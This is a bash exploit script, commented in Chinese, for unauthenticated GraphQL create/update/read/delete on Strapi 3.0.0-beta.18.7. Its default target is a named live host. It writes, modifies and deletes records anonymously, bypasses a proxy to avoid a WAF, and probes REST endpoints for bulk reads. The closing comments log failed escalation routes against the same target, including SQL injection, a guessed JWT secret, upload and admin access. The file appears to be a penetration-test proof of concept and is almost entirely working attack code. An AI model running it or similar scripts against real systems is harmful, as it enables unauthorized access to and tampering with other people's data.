#!/bin/bash
# Strapi 3.0.0-beta.18.7 GraphQL 无鉴权 CRUD 利用脚本
# 前置：无需任何账号/Token/Cookie；需 curl --noproxy '*' 直连（代理会被 WAF 拦）
# 用法：bash strapi_graphql_unauth_crud.sh <BASE_URL>
set -u
BASE="${1:-https://api-project.itheima.net}"
MARK="sectest_$(date +%s)"
GQL="$BASE/graphql"

gql() {
  curl --noproxy '*' -sS -m 25 "$GQL" -H 'Content-Type: application/json' --data "$1"
  echo
}

echo "[+] 目标: $BASE  标记: $MARK"
echo "=== 1) 未授权写入 newMedia / pTemplate / uiObject ==="
r1=$(gql "{\"query\":\"mutation { createNewMedia(input:{data:{ObjectName:\\\"$MARK\\\"}}){ newMedia{id ObjectName} } }\"}")
r2=$(gql "{\"query\":\"mutation { createPTemplate(input:{data:{code:\\\"$MARK\\\"}}){ pTemplate{id code} } }\"}")
r3=$(gql "{\"query\":\"mutation { createUiObject(input:{data:{title:\\\"$MARK\\\"}}){ uiObject{id title} } }\"}")
echo "$r1"; echo "$r2"; echo "$r3"

# 提取 id
NMID=$(echo "$r1" | grep -oE '"id":"[0-9]+"' | head -1 | grep -oE '[0-9]+')
TPID=$(echo "$r2" | grep -oE '"id":"[0-9]+"' | head -1 | grep -oE '[0-9]+')
UIID=$(echo "$r3" | grep -oE '"id":"[0-9]+"' | head -1 | grep -oE '[0-9]+')

echo "=== 2) 未授权 update ==="
gql "{\"query\":\"mutation { updateNewMedia(input:{where:{id:$NMID},data:{ObjectName:\\\"${MARK}_UPD\\\"}}){ newMedia{id ObjectName} } }\"}"

echo "=== 3) REST 持久化证明 ==="
curl --noproxy '*' -sS -m 20 "$BASE/new-medias" | grep -o "${MARK}_UPD" | head -1

echo "=== 4) 全量数据读取（匿名）==="
for ep in new-medias p-templates ui-objects p-contents java-objects; do
  code=$(curl --noproxy '*' -sS -m 20 -o /dev/null -w "%{http_code}" "$BASE/$ep")
  echo "GET /$ep => $code"
done

echo "=== 5) 清理 delete ==="
gql "{\"query\":\"mutation { deleteNewMedia(input:{where:{id:$NMID}}){ newMedia{id} } deletePTemplate(input:{where:{id:$TPID}}){ pTemplate{id} } deleteUiObject(input:{where:{id:$UIID}}){ uiObject{id} } }\"}"

echo "[*] 判据：出现 create 三型 200 返回新 id、REST 回读含标记、delete 成功 = 漏洞成立"
echo "[*] 升级死路（勿重复尝试）：sort SQLi 被 knex 反引号转义；JWT oursecret 已失效；upload 403；admin 无凭据"